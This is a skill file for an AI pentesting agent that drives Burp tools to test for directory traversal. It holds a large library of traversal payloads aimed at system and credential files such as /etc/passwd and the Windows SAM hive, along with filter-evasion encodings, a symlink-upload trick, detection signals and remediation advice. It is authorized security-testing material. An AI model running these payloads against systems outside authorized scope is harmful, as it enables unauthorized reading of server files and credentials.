---
skill: directory-traversal
name: Directory Traversal Testing
version: 1.0.0
category: file
severity: high
owasp: [A01:2021, A03:2021]
cwe: [CWE-22, CWE-23, CWE-35, CWE-200]
tags: [vapt, file, traversal, directory]
mcp_tools: [send_http1_request, get_proxy_history, get_sitemap, url_encode, set_active_editor_contents]
inputs: [target, endpoints_with_path, test_user]
outputs: [findings.json, poc/, evidence/]
---

# Directory Traversal

## Purpose
Detect `../`-based traversal — escaping from an intended directory
to read files elsewhere on the server.

## When to Use
- Any endpoint accepting a filename / path / file ID.
- Download endpoints.
- File viewer endpoints.
- Static asset serving.
- Image resize / thumbnail endpoints.

## Preconditions & Signals
- Endpoint reads a file specified by path-like param.
- Response contains file content.
- Error reveals filesystem path.
- Path characters (`.`, `/`, `\`) in param.
- `404` on nonexistent file with directory context.

## Agent Workflow
1. **Identify candidate params** — via `get_proxy_history` +
   `get_sitemap`. Look for `file`, `path`, `filename`, `file_name`,
   `file_path`, `dir`, `doc`, `document`, `page`, `template`, `view`,
   `resource`, `asset`, `img`, `image`, `download`, `attachment`.
2. **Baseline** — send a valid file, capture response. Note:
   - File content
   - Content-Type
   - Content-Length
   - Error messages on invalid file.
3. **Single traversal probe** — send `../` at start of file name:
   ```
   ?file=../../../etc/passwd
   ```
   Observe response.
4. **Depth escalation** — try 1, 2, 3, 4, 5, 6, 10 levels of `../`:
   ```
   ../etc/passwd
   ../../etc/passwd
   ../../../etc/passwd
   ...
   ```
5. **Windows target** — try `..\..\..\Windows\win.ini` or
   `..%5c..%5c..%5cWindows%5cwin.ini`.
6. **Filter evasion**:
   - `....//` (dots doubled)
   - `....\/` (slash)
   - `..%2f..%2f` (URL encoded)
   - `%2e%2e%2f%2e%2e%2f`
   - `..%c0%af..%c0%af` (overlong UTF-8)
   - `..%ef%bc%8f..%ef%bc%8f` (fullwidth)
   - `..%e0%80%af` (overlong)
   - `..%00../etc/passwd` (null byte)
   - `....//....//etc/passwd`
   - `..;/..;/etc/passwd` (Tomcat)
   - `.../...//` (double)
7. **Path truncation**:
   ```
   ../../etc/passwd\x00.jpg
   ../../etc/passwd%00.jpg
   ```
8. **Absolute path**:
   ```
   /etc/passwd
   file:///etc/passwd
   ```
9. **Symlink** (if upload + traversal):
   Upload symlink → symlink to `/etc/passwd` → access via normal file
   param.
10. **Confirm** — file content of `/etc/passwd` (or `win.ini`) returned.
11. **Evidence** — request, response with file content.

## Payload Library

**Linux — `/etc/passwd`**
```
../etc/passwd
../../etc/passwd
../../../etc/passwd
../../../../etc/passwd
../../../../../etc/passwd
../../../../../../etc/passwd
../../../../../../../etc/passwd
../../../../../../../../etc/passwd
../../../../../../../../../etc/passwd
../../../../../../../../../../etc/passwd
```

**Linux — `/etc/hostname` (smaller, safer canary)**
```
../../../../etc/hostname
../../../../etc/hosts
../../../../etc/issue
```

**Windows — `win.ini`**
```
..\Windows\win.ini
..\..\Windows\win.ini
..\..\..\Windows\win.ini
..\..\..\..\Windows\win.ini
..\..\..\..\..\Windows\win.ini
```

**Windows — other files**
```
..\Windows\System32\drivers\etc\hosts
..\Windows\System32\config\SAM
..\Windows\win.ini
..\boot.ini
```

**URL-encoded**
```
..%2f..%2f..%2fetc/passwd
%2e%2e%2f%2e%2e%2fetc/passwd
..%5c..%5c..%5cWindows%5cwin.ini
%2e%2e%5c%2e%2e%5cWindows%5cwin.ini
```

**Double URL-encoded**
```
..%252f..%252fetc/passwd
%252e%252e%252fetc/passwd
```

**Overlong UTF-8**
```
..%c0%af..%c0%afetc/passwd
..%c1%9c..%c1%9cetc/passwd
```

**Unicode variants**
```
..%e0%80%af..%e0%80%afetc/passwd
..%ef%bc%8f..%ef%bc%8fetc/passwd
..%ef%bc%bc..%ef%bc%bcWindows%ef%bc%bcwin.ini
```

**Doubled dots / slashes**
```
....//....//etc/passwd
....\/....\/etc/passwd
..\/..\/etc/passwd
..../..../etc/passwd
....//etc/passwd
```

**Null byte**
```
../../etc/passwd%00
../../etc/passwd%00.jpg
../../etc/passwd\x00.jpg
../../etc/passwd\x00.txt
```

**Tomcat / Spring specific**
```
..;/..;/etc/passwd
..;/..;/../etc/passwd
```

**Nginx alias traversal (CVE-2021-23017 adjacent)**
```
/static../etc/passwd
/static/../etc/passwd
/static..%2f..%2fetc/passwd
```

**PHP `open_basedir` bypass — path traversal to known PHP files**
```
../../../../usr/local/lib/php/...
../../../../var/www/html/index.php
```

**`file://` wrapper**
```
file:///etc/passwd
file://localhost/etc/passwd
file:///C:/Windows/win.ini
```

**When filename has extension enforced**
```
../../../../etc/passwd.jpg           (if app appends .jpg)
../../../../etc/passwd%00.jpg        (null byte truncation)
../../../../etc/passwd/.jpg          (slash)
```

**When filename is in body not query**
```json
{"file": "../../../etc/passwd"}
{"filename": "../../../../etc/passwd"}
{"path": "../../../etc/passwd"}
```

**When filename is base64**
```
base64("../../etc/passwd") = "Li4vLi4vZXRjL3Bhc3N3ZA=="
```
(Send base64 if endpoint decodes — cross-ref `83`.)

**When filename is in header**
```http
X-File: ../../../etc/passwd
X-Filename: ../../../../etc/passwd
```

**When filename is in cookie**
```http
Cookie: file=../../../etc/passwd
Cookie: document=../../../etc/passwd
```

**Symlink upload + traversal**
```
1. Upload a symlink `link` → `/etc/passwd`.
2. Access `?file=link`.
3. If server follows symlink → file content.
```
(Create via `tar` upload or `zip` upload + extract — see `86`.)

## Detection & Validation
| Signal | Meaning |
|---|---|
| `/etc/passwd` content returned | Traversal confirmed |
| `win.ini` content returned | Windows traversal confirmed |
| Error reveals filesystem path | Potential traversal |
| Response length differs after `../` | Traversal affecting path |
| App renames file with random extension | Traversal still possible via absolute path |

## False Positives
- App normalises path before use (blocked).
- App validates filename against allowlist (blocked).
- App returns 404 on traversal (blocked).
- Response is app's 404 page (not traversal).
- WAF blocks.

## Burp MCP Hooks
- `get_proxy_history` for path-accepting endpoints.
- `send_http1_request` for each payload.
- `set_active_editor_contents` for Repeater.
- `url_encode` for URL-encoded payloads.

## Reporting
Endpoint, param, technique, payload, file content, impact (file read),
CVSS.

## Remediation
- Allowlist filenames.
- Reject `..`, `/`, `\`, `%2e`, `%2f`, `%5c`, `%00`.
- Resolve path against base dir; verify `os.path.realpath(path).startswith(base)`.
- Use file IDs not paths.
- Canonicalise before validation.
- `open_basedir` (PHP).
- chroot / container / `path.resolve` with root.

## Safety & Rules
- Authorized scope only.
- Use test account.
- Only read canary (`/etc/passwd`); do not read secrets.
- Do not write files.
- Log every request.

## References
- OWASP: "Path Traversal"
- CWE-22 / CWE-23 / CWE-35
- PortSwigger: "Path traversal"
- OWASP WSTG: "Path Traversal"

## Card

```markdown
---
skill: directory-traversal
card: true
full: full/80-directory-traversal.md
severity: high
---
# Directory Traversal — Card

## Purpose
Escape intended directory via `../` to read arbitrary files.

## Load when
- Endpoint accepts filename / path
- Download / viewer endpoints

## Signals
- Param accepts filename → returns content
- `404` vs `200` differences on valid vs invalid paths

## Top payloads
| Technique | Payload |
|---|---|
| Basic Linux | `../../../../etc/passwd` |
| Basic Windows | `..\..\..\Windows\win.ini` |
| Doubled dots | `....//....//etc/passwd` |
| URL-encoded | `..%2f..%2fetc/passwd` |
| Overlong | `..%c0%af..%c0%afetc/passwd` |
| Null byte | `../../etc/passwd%00.jpg` |
| Tomcat | `..;/..;/etc/passwd` |

## MCP tools
`send_http1_request`, `url_encode`, `set_active_editor_contents`,
`get_proxy_history`.

## Confirmed when
- `/etc/passwd` returned (Linux) → confirmed
- `win.ini` returned (Windows) → confirmed

## Load full skill for
- Full encoding / filter-bypass catalogue
- Nginx alias traversal
- Symlink upload escalation

## Cross-refs
- LFI → `81` · RFI → `82`
- Arbitrary read → `83` · write → `84`
- Zip slip → `86`
```